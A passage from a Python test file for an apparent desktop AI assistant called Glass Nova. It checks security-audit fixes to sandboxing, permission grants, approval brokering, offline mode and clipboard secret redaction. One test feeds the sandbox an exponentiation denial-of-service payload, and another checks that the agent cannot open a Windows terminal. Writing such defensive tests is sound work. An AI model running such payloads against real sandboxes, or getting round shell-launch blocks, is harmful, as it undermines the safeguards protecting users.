        self.assertEqual(ls.chunk_count, 1)
        self.assertTrue(ls.stop().ok)

        # 9. _select_installer_asset skips source ZIP when frozen
        payload = {
            "assets": [{
                "name": "GlassNova-v2.0.0-Windows.zip",
                "size": 12345,
                "browser_download_url": "https://github.com/tejaswaroop30/Glass-Nova/releases/download/v2.0.0/GlassNova-v2.0.0-Windows.zip",
            }]
        }
        with patch.object(nova_updater.sys, "frozen", True, create=True):
            name, _, _, _ = nova_updater._select_installer_asset(payload, "")
            self.assertEqual(name, "")

    def test_batch4_remaining_audit_fixes(self):
        import json
        import pc_assistant as pa
        from nova.workflows import ipc as wf_ipc
        import nova_productivity
        import nova_workspace
        import nova_local_knowledge as nlk
        from nova_attachments import prepare_attachment

        # 1. H2: pc_assistant shares the exact _pending_step_approvals dict with nova.workflows.ipc
        self.assertIs(pa._pending_step_approvals, wf_ipc._pending_step_approvals)
        self.assertIs(pa._pending_step_approvals_lock, wf_ipc._pending_step_approvals_lock)

        # 2. H9: Sandbox blocks/guards attribute AugAssign exponentiation DoS
        res_aug = nlk.run_safe_python("class B:\n    pass\nb = B()\nb.x = 10\nb.x **= 999999")
        self.assertFalse(res_aug["ok"])

        # 3. H10: is_safe_ics_url rejects non-443 ports
        self.assertTrue(nova_productivity.is_safe_ics_url("https://calendar.google.com/calendar/ical/test.ics"))
        self.assertFalse(nova_productivity.is_safe_ics_url("https://calendar.google.com:8443/calendar/ical/test.ics"))

        # 4. Medium: grant_by_voice(scope="once") sets once_grants_until instead of permanent session grant
        permissions.revoke_all()
        granted = permissions.grant_by_voice("screen", scope="once")
        self.assertIn("screen_view", granted)
        self.assertFalse(permissions.is_granted("screen_view"))
        self.assertIn("screen_view", permissions.once_grants_until)
        permissions.revoke_all()

        # 5. Medium: prepare_attachment rejects corrupt/non-image bytes disguised as .png
        with tempfile.TemporaryDirectory() as td:
            fake_img = Path(td) / "corrupt.png"
            fake_img.write_bytes(b"not a real png file at all")
            att = prepare_attachment(fake_img)
            self.assertFalse(att.ok)

        # 6. Low: workspace_modes.json skips single malformed entry without losing valid modes
        with tempfile.TemporaryDirectory() as td:
            wm_path = Path(td) / "workspace_modes.json"
            wm_path.write_text(json.dumps({
                "broken": {"mode_id": "broken", "focus_minutes": "not_an_int"},
                "custom": {"mode_id": "custom", "label": "My Custom", "focus_minutes": 25},
            }), encoding="utf-8")
            loaded = nova_workspace.load_workspace_modes(path=wm_path)
            self.assertIn("custom", loaded)
            self.assertNotIn("broken", loaded)

        # 7. Low: try_handle_productivity_command preserves original casing for calendar/email titles
        with patch.object(nova_productivity, "open_google_calendar_event", return_value=(True, "ok")) as m_cal:
            nova_productivity.try_handle_productivity_command("create calendar event Q4 Roadmap Review")
            m_cal.assert_called_once_with(title="Q4 Roadmap Review")
        with patch.object(nova_productivity, "open_gmail_compose", return_value=(True, "ok")) as m_mail:
            nova_productivity.try_handle_productivity_command("draft email subject Project Apollo Update")
            m_mail.assert_called_once_with(subject="Project Apollo Update")

    def test_deep_audit_critical_and_high_fixes(self):
        import urllib.error
        import nova_local_knowledge as nlk
        import screen_agent
        import nova_offline_ai as noai
        import nova_copilot
        import nova_clipboard_ai
        import nova_audio
        from nova.audio import sensitivity as audio_sens
        from nova_action_router import ApprovedActionBroker
        import pc_assistant as pa

        # C2: LocalKnowledgeStore auto-reloads when index file changes across processes
        with tempfile.TemporaryDirectory() as td:
            idx_path = Path(td) / "kb.json"
            docs_dir = Path(td) / "notes"
            docs_dir.mkdir()
            (docs_dir / "hello.txt").write_text("Glass Nova cross-process knowledge sync works cleanly.", encoding="utf-8")
            store_ui = nlk.LocalKnowledgeStore(index_file=idx_path)
            store_bg = nlk.LocalKnowledgeStore(index_file=idx_path)
            self.assertEqual(store_bg.list_folders(), [])
            res_add = store_ui.add_folder(str(docs_dir))
            self.assertTrue(res_add["ok"])
            self.assertEqual(len(store_bg.list_folders()), 1)

        # C3: Offline mode blocks query_vision_json and analyze_region_bytes from calling Gemini Cloud
        try:
            screen_agent.set_offline_mode(True)
            with patch.object(screen_agent, "get_client") as m_gc:
                self.assertIsNone(screen_agent.query_vision_json([], "sys"))
                m_gc.assert_not_called()
        finally:
            screen_agent.set_offline_mode(False)

        # H2: Ollama HTTP 500 (HTTPError subclass of URLError) triggers CPU fallback instead of aborting
        client = noai.OllamaClient(base_url="http://127.0.0.1:11434")
        calls = []
        def _fake_req(path, payload=None, timeout=45.0):
            calls.append(payload)
            if len(calls) == 1:
                raise urllib.error.HTTPError("http://127.0.0.1:11434/api/chat", 500, "CUDA OOM", {}, None)
            return {"message": {"content": "Recovered on CPU"}}
        with patch.object(client, "select_best_model", return_value="qwen2.5:3b"), \
             patch.object(client, "_http_json", side_effect=_fake_req):
            out = client.chat([{"role": "user", "content": "hi"}])
        self.assertTrue(out["ok"])
        self.assertTrue(out["cpu_mode"])
        self.assertEqual(len(calls), 2)

        # H3: Error Doctor prompt references registered look_at_screen tool
        prompt = nova_copilot.build_error_doctor_prompt("VS Code")
        self.assertIn("look_at_screen", prompt)
        self.assertNotIn("inspect_screen", prompt)

        # H4: Smart Clipboard AI redacts passwords, Bearer tokens, AWS/Slack keys
        scrubbed, changed = nova_clipboard_ai.redact_clipboard_secrets(
            "password=supersecret Bearer tok12345 AKIAIOSFODNN7EXAMPLE"
        )
        self.assertTrue(changed)
        self.assertNotIn("supersecret", scrubbed)
        self.assertNotIn("AKIAIOSFODNN7EXAMPLE", scrubbed)

        # H5: set_mic_sensitivity syncs nova_audio.MIC_NOISE_GATE_RMS immediately
        audio_sens.set_mic_sensitivity(sensitivity=90)
        self.assertEqual(nova_audio.MIC_NOISE_GATE_RMS, audio_sens.MIC_NOISE_GATE_RMS)

        # H6: ApprovedActionBroker prefixes human-readable offline descriptions with "Execute "
        seen_descs = []
        broker = ApprovedActionBroker(
            approval=lambda _a: True,
            permission_checker=lambda _cat, d: (seen_descs.append(d) or True),
        )
        broker.register("take_screenshot", lambda: {"ok": True, "verified": True})
        broker.execute({"action": "take_screenshot", "arguments": {}, "description": "Take a screenshot"})
        self.assertTrue(seen_descs and seen_descs[0].startswith("Execute "))

        # H7: hand_gesture_control("resume") checks media_access when stopped
        permissions.revoke_all()
        with patch.object(pa.gesture_manager, "resume") as m_res, \
             patch.object(type(pa.gesture_manager), "is_running", new_callable=lambda: property(lambda _s: False)):
            r_res = pa.hand_gesture_control(action="resume")
        self.assertFalse(r_res["ok"])
        self.assertTrue(r_res.get("permission_denied"))
        m_res.assert_not_called()

    def test_deep_audit_medium_and_low_fixes(self):
        import nova_offline_ai as noai
        import nova_offline_agent as noa
        import nova_productivity
        import screen_agent
        import tools
        from nova.tools.validation import validate_proposed_action

        # 1. ConversationContextManager.get_recent_turns() & 0.0.0.0 Ollama host normalization
        ctx = noai.ConversationContextManager()
        ctx.add_turn("user", "Hello")
        ctx.add_turn("assistant", "Hi!")
        recent = ctx.get_recent_turns(limit=2)
        self.assertEqual(len(recent), 2)
        self.assertEqual(recent[-1]["content"], "Hi!")
        ol = noai.OllamaClient(base_url="http://0.0.0.0:11434")
        self.assertEqual(ol.base_url, "http://127.0.0.1:11434")

        # 2. _extract_action_plan_json ignores JSON quoted inside prose explanations
        prose = 'Here is an example: {"mode": "plan", "steps": [{"action": "open_app", "arguments": {"app": "calc"}}]}'
        self.assertIsNone(noa._extract_action_plan_json(prose))
        standalone = '{"mode": "plan", "steps": [{"action": "open_app", "arguments": {"app": "calc"}}]}'
        self.assertIsNotNone(noa._extract_action_plan_json(standalone))

        # 3. Calendar ICS URL saved via DPAPI and skipped in Offline Mode
        with tempfile.TemporaryDirectory() as td:
            cfg = Path(td) / "prod.json"
            ok, _ = nova_productivity.save_calendar_ics_url("https://calendar.google.com/calendar/ical/test.ics", config_path=cfg)
            self.assertTrue(ok)
            self.assertEqual(nova_productivity.load_calendar_ics_url(config_path=cfg), "https://calendar.google.com/calendar/ical/test.ics")
        try:
            screen_agent.set_offline_mode(True)
            with patch.object(nova_productivity, "load_calendar_ics_url", return_value="https://calendar.google.com/calendar/ical/test.ics"), \
                 patch.object(nova_productivity, "fetch_ics_events_today") as m_fetch:
                reply = nova_productivity.try_handle_productivity_command("good morning nova")
                self.assertIsNotNone(reply)
                m_fetch.assert_not_called()
        finally:
            screen_agent.set_offline_mode(False)

        # 4. open_app blocks "windows terminal" with space
        r_wt = tools.open_app("windows terminal")
        self.assertFalse(r_wt["ok"])

        # 5. ACTION_SCHEMAS allows app_control(force=True) and take_screenshot(path=...)
        ok_ac, _ = validate_proposed_action({"action": "app_control", "arguments": {"action": "close", "app": "notepad", "force": True}})
        self.assertTrue(ok_ac)
        ok_ss, _ = validate_proposed_action({"action": "take_screenshot", "arguments": {"path": "shot.png"}})
        self.assertTrue(ok_ss)


if __name__ == "__main__":
    unittest.main()
